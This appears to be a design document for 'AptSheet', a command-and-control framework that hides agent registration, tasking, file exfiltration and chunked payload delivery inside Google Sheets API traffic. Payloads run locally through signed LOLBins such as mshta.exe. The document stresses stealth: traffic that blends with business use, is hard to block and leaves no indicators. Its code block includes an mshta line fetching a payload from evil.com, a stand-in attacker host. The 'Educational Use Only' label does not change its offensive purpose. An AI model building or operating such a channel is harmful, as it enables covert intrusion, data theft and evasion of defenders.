# AptSheet C2 Architecture

**Core Principle: 100% Google Sheets API Communication**

---

## 🎯 Architecture Overview

```
┌─────────────────────────────────────────────────────────────┐
│                   Google Sheets (Cloud)                      │
│  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐      │
│  │ Master Sheet │  │ Agent Sheet  │  │ Agent Sheet  │      │
│  │  (Registry)  │  │   (Agent 1)  │  │   (Agent 2)  │      │
│  └──────────────┘  └──────────────┘  └──────────────┘      │
└─────────────────────────────────────────────────────────────┘
         ▲                    ▲                    ▲
         │                    │                    │
         │ Google Sheets API (HTTPS)               │
         │ (Only Communication Channel)            │
         │                    │                    │
    ┌────┴────┐          ┌────┴────┐         ┌────┴────┐
    │ C2      │          │ Agent 1 │         │ Agent 2 │
    │ Server  │          │ (Target)│         │ (Target)│
    └─────────┘          └─────────┘         └─────────┘
```

---

## 🔒 Communication Rules

### ✅ ALLOWED

**ALL communication goes through Google Sheets API:**

1. **Registration**
   ```
   Agent → Google Sheets API → Master Sheet
   ```

2. **Heartbeats**
   ```
   Agent → Google Sheets API → Agent Sheet (Heartbeat tab)
   ```

3. **Task Polling**
   ```
   Agent → Google Sheets API → Agent Sheet (Tasks tab)
   C2 → Google Sheets API → Agent Sheet (Tasks tab)
   ```

4. **Data Exfiltration**
   ```
   Agent → Google Sheets API → Agent Sheet (Data tab)
   ```

5. **Payload Delivery**
   ```
   C2 → Google Sheets API → Agent Sheet (Data tab, chunked)
   Agent → Google Sheets API → Downloads chunks
   ```

6. **Results**
   ```
   Agent → Google Sheets API → Agent Sheet (Data tab)
   ```

### ❌ FORBIDDEN

**NO direct network connections for C2:**

- ❌ Direct HTTP/HTTPS to attacker server
- ❌ Direct IP connections
- ❌ DNS requests to attacker domains
- ❌ WebSocket connections
- ❌ FTP, SSH, or any other protocol to attacker infrastructure

**The ONLY network destination is: `sheets.googleapis.com`**

---

## 📦 Payload Delivery Architecture

### Correct Workflow

```
Step 1: C2 Uploads Payload
┌────────┐
│ C2     │ Reads: payload.exe (local file)
│ Server │ Chunks: 5KB pieces
└────┬───┘ Encodes: Base64
     │
     │ Google Sheets API
     ▼
┌─────────────────┐
│ Google Sheets   │ Stores: Chunks in Data tab
│ Agent Sheet     │ Metadata: filename, hash, chunks
└─────────────────┘

Step 2: C2 Creates Task
┌────────┐
│ C2     │ Creates: execute_payload task
│ Server │ Args: "session_id|mshta"
└────┬───┘
     │ Google Sheets API
     ▼
┌─────────────────┐
│ Google Sheets   │ Stores: Task in Tasks tab
│ Agent Sheet     │ Status: pending
└─────────────────┘

Step 3: Agent Polls for Tasks
┌─────────┐
│ Agent   │ Polls: Every 30s
│ (Target)│ Reads: Tasks from sheet
└────┬────┘
     │ Google Sheets API
     ▼
┌─────────────────┐
│ Google Sheets   │ Returns: Pending tasks
│ Agent Sheet     │
└─────────────────┘

Step 4: Agent Downloads Payload
┌─────────┐
│ Agent   │ Reads: Data chunks by session_id
│ (Target)│ Reassembles: Original payload
└────┬────┘ Verifies: SHA256 hash
     │ Google Sheets API
     ▼
┌─────────────────┐
│ Google Sheets   │ Returns: All chunks
│ Agent Sheet     │
└─────────────────┘

Step 5: Agent Executes Locally
┌─────────┐
│ Agent   │ Saves: /tmp/payload.exe
│ (Target)│ Executes: Via LOLBin (mshta.exe)
└─────────┘ (LOCAL execution, NO network!)

Step 6: Agent Reports Result
┌─────────┐
│ Agent   │ Uploads: Execution result
│ (Target)│ Updates: Task status
└────┬────┘
     │ Google Sheets API
     ▼
┌─────────────────┐
│ Google Sheets   │ Stores: Result
│ Agent Sheet     │ Task: completed
└─────────────────┘
```

---

## 🔥 Why This Architecture?

### Stealth Benefits

1. **Legitimate Traffic**
   - All traffic is HTTPS to `sheets.googleapis.com`
   - Looks like normal Google Workspace usage
   - Used by millions of businesses daily

2. **Hard to Block**
   - Blocking Google Sheets = breaking legitimate business apps
   - Most organizations can't block it

3. **No IOCs**
   - No attacker IPs in network logs
   - No suspicious domain connections
   - No custom protocols

4. **Blends In**
   - Traffic patterns match real Google Sheets usage
   - API calls look like spreadsheet operations
   - Hard to distinguish from legitimate users

### Operational Benefits

1. **Infrastructure**
   - No C2 servers to maintain
   - No domains to register
   - No IP addresses to rotate
   - Google handles availability/uptime

2. **Resilience**
   - Google's infrastructure is always available
   - No single point of failure
   - Automatic scaling

3. **Cost**
   - Free tier available
   - No VPS costs
   - No domain registration fees

---

## 🛠️ Component Roles

### C2 Server (`server/`)

**Purpose:** Operator interface to manage agents

**Communication:**
- Reads from: Google Sheets (agent data, results)
- Writes to: Google Sheets (tasks, payloads)
- NEVER: Direct connection to agents

**Components:**
- `server.py` - Monitor master sheet
- `cli.py` - Command-line interface
- `web_ui.py` - Web dashboard
- `file_reconstructor.py` - Reassemble exfiltrated files

### Agent (`agent/`)

**Purpose:** Execute on target machine

**Communication:**
- Reads from: Google Sheets (tasks)
- Writes to: Google Sheets (results, heartbeats, data)
- NEVER: Direct connection to C2 server

**Components:**
- `agent.py` - Main loop
- `registration.py` - Auto-register with master sheet
- `exfiltration.py` - Upload files/data
- `tasking.py` - Execute commands
- `payload_loader.py` - Download payloads from sheets
- `lolbins.py` - Local execution primitives (internal only)

### Google Sheets (Cloud)

**Purpose:** Communication channel (C2 infrastructure)

**Structure:**
- **Master Sheet:** Agent registry
- **Per-Agent Sheets:** Individual communication channels
  - Tasks tab: Commands from C2
  - Data tab: Files/results from agent
  - Heartbeat tab: Status updates

---

## 🔍 Traffic Analysis Perspective

### What an Analyst Sees

```
Network Traffic Log:
───────────────────────────────────────────────
Timestamp  | Source        | Destination           | Protocol
───────────────────────────────────────────────
10:30:01   | 192.168.1.50  | sheets.googleapis.com | HTTPS
10:30:15   | 192.168.1.50  | sheets.googleapis.com | HTTPS
10:30:45   | 192.168.1.50  | sheets.googleapis.com | HTTPS
10:31:02   | 192.168.1.50  | sheets.googleapis.com | HTTPS
───────────────────────────────────────────────

TLS Inspection (SNI):
  sheets.googleapis.com

HTTP Headers:
  User-Agent: google-api-python-client/2.100.0
  Authorization: Bearer <Google OAuth token>
  
API Calls:
  POST /v4/spreadsheets/{id}/values:append
  GET /v4/spreadsheets/{id}/values/{range}
```

**Analyst's Perspective:**
- "Looks like legitimate Google Sheets usage"
- "Could be business application"
- "Matches normal API patterns"
- "No obvious IOCs"

---

## 🎯 LOLBins Role in Architecture

### What LOLBins Do

**LOLBins = Local execution primitives**

- Execute payloads AFTER they're downloaded from Google Sheets
- Use Microsoft/Apple signed binaries (already trusted)
- Run on agent machine (LOCAL execution)

### What LOLBins DON'T Do

- ❌ Download from external URLs
- ❌ Connect to C2 servers
- ❌ Bypass Google Sheets architecture
- ❌ Make external network connections

### Correct Usage

```python
# ✅ CORRECT: Download from Sheets, execute locally
# C2 side
upload_payload_to_sheet(agent_id, payload_bytes)
create_task(agent_id, "execute_payload", "session_id|mshta")

# Agent side (internal workflow)
1. Download chunks from Google Sheets
2. Reassemble payload
3. Save to /tmp/payload.exe
4. Execute via LOLBin (mshta.exe) - LOCAL ONLY
5. Upload result to Google Sheets

# ❌ WRONG: Direct URL execution (NOT IMPLEMENTED!)
task(agent_id, "lolbin", "mshta|http://evil.com/payload.hta")
# This violates the architecture - NO external connections!
```

---

## 📊 Data Flow Examples

### Example 1: File Exfiltration

```
User File (Target) → Agent → Google Sheets → C2 → Reconstructed File
                      ↓
                   Chunk 5KB
                   Encode Base64
                   Upload to Sheets
                                 ↓
                              Download chunks
                              Reassemble
                              Verify hash
```

### Example 2: Command Execution

```
Operator → C2 → Google Sheets → Agent → Execute → Google Sheets → C2 → Display
   ↓        ↓         ↓          ↓                      ↓         ↓
  "ls"   Create    Store      Download               Upload    Show
         Task      Task       Task                   Result   Result
```

### Example 3: Payload Delivery

```
C2 Payload File → C2 → Google Sheets → Agent → Download → Execute → Result → C2
       ↓           ↓          ↓          ↓          ↓         ↓
   payload.exe  Chunk    Store chunks  Get chunks  Save   mshta.exe
                5KB                                  temp   (LOCAL!)
```

---

## ⚠️ Security Considerations

### What Protects This Architecture

1. **Google OAuth**
   - Service account credentials
   - Scoped to specific sheets
   - Can be rotated

2. **HTTPS Encryption**
   - All traffic encrypted
   - TLS 1.3
   - Google's infrastructure

3. **No Direct Links**
   - C2 and agents never communicate directly
   - No reverse connections
   - No callback URLs

### What Doesn't (Limitations)

1. **Google Can See Everything**
   - Google owns the infrastructure
   - Can view sheet contents
   - Can detect API abuse

2. **API Quotas**
   - 100 requests per 100 seconds
   - Must respect rate limits
   - Can't burst traffic

3. **Sheet Access**
   - Anyone with sheet access can see data
   - Service account must have Editor permissions
   - Access controls matter

---

## 🚀 Summary

**AptSheet C2 Architecture = 100% Google Sheets**

✅ ALL communication via Google Sheets API  
✅ No direct C2 server connections  
✅ Legitimate-looking traffic  
✅ Hard to block without breaking business apps  
✅ No custom infrastructure needed  

❌ NO direct IP/domain connections  
❌ NO external URLs for payloads  
❌ NO bypassing Sheets architecture  

**LOLBins are LOCAL execution primitives, not C2 communication tools.**

---

**Maintained by:** Matisse, Maria, Johannes  
**Educational Use Only**
